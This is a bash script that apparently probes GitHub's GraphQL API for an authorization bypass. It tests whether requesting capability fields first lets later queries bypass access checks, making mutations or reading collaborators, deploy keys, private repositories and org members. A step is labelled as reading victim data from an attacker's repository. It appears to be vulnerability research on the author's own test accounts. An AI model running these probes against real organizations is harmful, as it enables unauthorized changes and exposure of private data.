#!/usr/bin/env bash
set +e
API=https://api.github.com
I169='I_kwDORspX2c8AAAABLSZRNg'
I167='I_kwDORspX2c8AAAABLRgHCQ'
F_PRIO='IFSS_kgDOAmmK5g'; O_PRIO_LOW='IFSSO_kgDOBDibLw'; O_PRIO_MED='IFSSO_kgDOBDibLg'
CAN='IFCHAIN-9QF3K7ZR2XW8'

gql() { local label="$1"; shift; local q="$1"
  printf '%s\n' "===== GQL $label ====="
  python3 - "$q" <<'PY'
import json,sys
json.dump({"query":sys.argv[1]}, open("/tmp/q.json","w"))
PY
  printf -- '-- request:\n'; cat /tmp/q.json; printf '\n\n-- response:\n'
  curl -s -D - -w '\nHTTP_STATUS:%{http_code}\n' -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' -X POST "$API/graphql" --data-binary @/tmp/q.json
  printf '%s\n' "===== END GQL $label ====="; }

echo "############ I0 ############"
gql I0 '{viewer{login databaseId}}'

echo "############ IDEA-2  serial mutation roots: does the memo unlock the FORBIDDEN mutations? ############"
echo "#### P1 = CONTROL: multi-root mutation, primer NOT resolved (payloads select clientMutationId only)"
gql P1 "mutation{p:setIssueFieldValue(input:{issueId:\"$I169\",issueFields:[{fieldId:\"$F_PRIO\",singleSelectOptionId:\"$O_PRIO_LOW\"}]}){clientMutationId} c:addComment(input:{subjectId:\"$I169\",body:\"$CAN-CTRL\"}){clientMutationId} t:updateIssue(input:{id:\"$I169\",title:\"$CAN-CTRL-TITLE\"}){clientMutationId} r:addReaction(input:{subjectId:\"$I169\",content:ROCKET}){clientMutationId}}"
echo "#### P2 = TEST: byte-near-identical, but the FIRST root's payload resolves the capability fields"
gql P2 "mutation{p:setIssueFieldValue(input:{issueId:\"$I169\",issueFields:[{fieldId:\"$F_PRIO\",singleSelectOptionId:\"$O_PRIO_MED\"}]}){issue{viewerCanUpdateMetadata viewerCanSetFields}} c:addComment(input:{subjectId:\"$I169\",body:\"$CAN-PRIMED\"}){clientMutationId} t:updateIssue(input:{id:\"$I169\",title:\"$CAN-PRIMED-TITLE\"}){clientMutationId} r:addReaction(input:{subjectId:\"$I169\",content:ROCKET}){clientMutationId}}"
echo "#### P3 = definition layer after a primer (rename only, reversible)"
gql P3 "mutation{p:setIssueFieldValue(input:{issueId:\"$I169\",issueFields:[{fieldId:\"$F_PRIO\",singleSelectOptionId:\"$O_PRIO_LOW\"}]}){issue{viewerCanUpdateMetadata}} d:updateIssueField(input:{id:\"$F_PRIO\",name:\"$CAN-RENAME\"}){clientMutationId}}"
echo "#### P4 = read back through the primed read path"
gql P4 "{node(id:\"$I169\"){... on Issue{viewerCanSetFields title reactions(first:5){totalCount nodes{content user{login}}} comments(last:5){totalCount nodes{body author{login}}}}}}"

echo "############ IDEA-3  what ELSE consults the memo ############"
echo "#### G1 = org definition layer with a REAL primer placed FIRST (X5 had it second, D3 used a non-primer)"
gql G1u '{organization(login:"tooforg"){issueFields(first:20){totalCount}}}'
gql G1 '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields}} organization(login:"tooforg"){issueFields(first:20){totalCount nodes{__typename ... on IssueFieldSingleSelect{id name visibility options{id name}} ... on IssueFieldDate{id name visibility}}}}}'
echo "#### G2 = repository-level privileged connections, unprimed twin then primed"
gql G2u '{repository(owner:"tooforg",name:"public-test-repo"){collaborators(first:10){totalCount nodes{login}} vulnerabilityAlerts(first:5){totalCount} branchProtectionRules(first:5){totalCount nodes{pattern}} deployKeys(first:5){totalCount} environments(first:5){totalCount nodes{name}}}}'
gql G2p '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanUpdateMetadata} collaborators(first:10){totalCount nodes{login}} vulnerabilityAlerts(first:5){totalCount nodes{vulnerableManifestPath}} branchProtectionRules(first:5){totalCount nodes{pattern}} deployKeys(first:5){totalCount nodes{title}} environments(first:5){totalCount nodes{name}}}}'
echo "#### G3 = organization-level privileged connections"
gql G3u '{organization(login:"tooforg"){membersWithRole(first:20){totalCount nodes{login}} teams(first:10){totalCount nodes{slug}} repositories(first:20,privacy:PRIVATE){totalCount nodes{nameWithOwner}}}}'
gql G3p '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields}} organization(login:"tooforg"){membersWithRole(first:20){totalCount nodes{login}} teams(first:10){totalCount nodes{slug}} repositories(first:20,privacy:PRIVATE){totalCount nodes{nameWithOwner}} ipAllowListEntries(first:5){totalCount}}}'
echo "#### G4 = prime from an issue in the ATTACKER'S OWN repo, read victim data in the same request"
gql G4 '{a:repository(owner:"toofikz2",name:"if-actor-probe"){issue(number:1){viewerCanSetFields viewerCanUpdateMetadata}} b:repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldDateValue{value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}'

echo "############ IDEA-3b  representation axis: @include / @skip and fragments on the primer ############"
gql D1 'query($on:Boolean!){repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields @include(if:$on) issueFieldValues(first:20){totalCount}}}}'
gql D2 '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){...P issueFieldValues(first:20){totalCount}}}} fragment P on Issue{viewerCanSetFields}'

echo "############ DONE ROUND 6 ############"
